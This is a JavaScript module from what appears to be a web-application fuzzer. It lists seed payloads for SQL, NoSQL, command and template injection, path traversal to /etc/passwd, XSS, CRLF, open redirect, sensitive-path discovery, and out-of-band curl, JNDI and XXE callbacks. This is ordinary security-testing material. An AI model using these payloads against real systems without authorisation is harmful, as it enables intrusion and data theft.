// Fuzzer vulnerability categories. Each id maps to a detection in src-tauri/src/fuzz.rs
// (SQL errors, file contents, command output, delays, reflections, template evaluation, …).
// These are short, representative seed lists — edit or extend them per project in the Fuzzer,
// and extensions can register further categories.

export const CATEGORIES = [
  {
    id: 'sqli',
    name: 'SQL injection',
    description: 'Quote-breaking, boolean, error-based and time-based inputs. Detects database errors and ~5 s delays against the baseline.',
    payloads: [
      "'", '"', '`', "')", "\\",
      "' OR '1'='1'-- -", "' OR 1=1-- -",
      "1' ORDER BY 100-- -",
      "' UNION SELECT NULL-- -",
      "' AND SLEEP(5)-- -", "'||pg_sleep(5)--", "'; WAITFOR DELAY '0:0:5'--",
    ],
  },
  {
    id: 'lfi',
    name: 'Path traversal / LFI',
    description: 'Directory-traversal sequences (plain, URL-encoded, double-encoded) and a PHP wrapper. Detects /etc/passwd and win.ini contents.',
    payloads: [
      '../../../../../../../../etc/passwd',
      '....//....//....//....//etc/passwd',
      '..%2f..%2f..%2f..%2f..%2fetc%2fpasswd',
      '..%252f..%252f..%252fetc%252fpasswd',
      '/etc/passwd',
      'php://filter/convert.base64-encode/resource=index',
      '..\\..\\..\\..\\windows\\win.ini',
    ],
  },
  {
    id: 'cmdi',
    name: 'OS command injection',
    description: 'Shell separators with an arithmetic marker (echo BLCHY$((1336+1)) resolves to BLCHY1337 only if executed) and sleeps.',
    payloads: [
      ';echo BLCHY$((1336+1))',
      '|echo BLCHY$((1336+1))',
      '`echo BLCHY$((1336+1))`',
      '$(echo BLCHY$((1336+1)))',
      ';sleep 5',
      '$(sleep 5)',
      '| ping -n 6 127.0.0.1',
    ],
  },
  {
    id: 'xss',
    name: 'Cross-site scripting',
    description: 'Tag, attribute and script-context breakouts. Detects payloads reflected without encoding (confirm exploitability by hand).',
    payloads: [
      '<x7>', '"><x7>', "'><x7>",
      '<svg onload=report(1)>',
      '"><svg onload=report(1)>',
      '" x=y onmouseover=report(1) z="',
      "'-report(1)-'",
    ],
  },
  {
    id: 'ssti',
    name: 'Server-side template injection',
    description: 'Arithmetic probes across common engines. Detects 1337*1337 = 1787569 appearing in the response.',
    payloads: ['{{1337*1337}}', '${1337*1337}', '<%= 1337*1337 %>', '#{1337*1337}', '*{1337*1337}'],
  },
  {
    id: 'nosqli',
    name: 'NoSQL injection',
    description: 'Operator-injection strings for MongoDB-style backends. Detects NoSQL driver errors against the baseline.',
    payloads: ["' || '1'=='1", '{"$gt":""}', '{"$ne":null}', '[$ne]=1', "'; return true; var x='"],
  },
  {
    id: 'redirect',
    name: 'Open redirect',
    description: 'Redirect targets pointing at an external marker host. Detects a Location header sending you to belchy.example.',
    payloads: ['//belchy.example', 'https://belchy.example', '/\\belchy.example', 'https:belchy.example', '////belchy.example'],
  },
  {
    id: 'crlf',
    name: 'CRLF / header injection',
    description: 'Encoded carriage-return/line-feed probes. Detects an injected header appearing in the response.',
    payloads: ['%0d%0aBelchy-CRLF:1', '%0aBelchy-CRLF:1', '%E5%98%8A%E5%98%8DBelchy-CRLF:1', '%0d%0aSet-Cookie:belchycrlf=1'],
  },
  {
    id: 'discovery',
    name: 'Content discovery',
    description: 'Forced browsing: each payload is a path. Mark the path — template GET /§FUZZ§ — and add a wordlist file. Flags anything that is not the 404 baseline.',
    payloads: [
      'admin', 'login', 'robots.txt', 'sitemap.xml', '.git/config', '.env', 'backup.zip', 'backup.tar.gz', 'config.php', 'wp-login.php',
      'api', 'api/v1', 'actuator', 'actuator/env', 'phpinfo.php', 'server-status', 'test', 'dev', 'old', 'debug', '.well-known/security.txt',
    ],
  },
  {
    id: 'mining',
    name: 'Parameter mining',
    description: 'Finds hidden parameters. Mark the query — template GET /path?§FUZZ§ — and add a param wordlist. Flags any candidate that changes the response, or whose value is reflected.',
    payloads: [
      'debug=1', 'test=1', 'admin=1', 'id=1', 'user=1', 'role=admin', 'format=json', 'callback=blchzmine', 'q=blchzmine', 'search=blchzmine',
      'page=1', 'limit=1', 'sort=1', 'order=1', 'fields=all', 'include=all', 'verbose=1', 'source=1', 'preview=1', 'draft=1',
    ],
  },
  {
    id: 'oob',
    name: 'Out-of-band (SSRF / RCE)',
    description: 'Payloads carrying an {{oob}} callback URL. A hit on the OOB listener (Settings → Out-of-band) is raised as an issue; nothing shows in the response. Turn the listener on first.',
    payloads: [
      '{{oob}}',
      'http://{{oob}}/',
      'http://{{oob}}/x',
      ';curl {{oob}};',
      '|curl {{oob}}|',
      '`curl {{oob}}`',
      '$(curl {{oob}})',
      '${jndi:ldap://{{oob}}/x}',
      '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://{{oob}}/xxe">]><r>&x;</r>',
    ],
  },
  {
    id: 'custom',
    name: 'Custom',
    description: 'Your own payloads with a custom "found" regex (set it in the Fuzzer options).',
    payloads: [],
  },
];

const BY_ID = Object.fromEntries(CATEGORIES.map((c) => [c.id, c]));

export function categoryName(id) {
  return BY_ID[id] ? BY_ID[id].name : id;
}

export function category(id) {
  return BY_ID[id] || null;
}

/** Registers an extra category (used by extensions). Replaces one with the same id. */
export function registerCategory(cat) {
  if (!cat || !cat.id) return;
  const norm = { id: cat.id, name: cat.name || cat.id, description: cat.description || '', payloads: Array.isArray(cat.payloads) ? cat.payloads : [], fromExtension: true };
  const i = CATEGORIES.findIndex((c) => c.id === norm.id);
  if (i === -1) CATEGORIES.splice(CATEGORIES.length - 1, 0, norm);
  else CATEGORIES[i] = norm;
  BY_ID[norm.id] = norm;
}
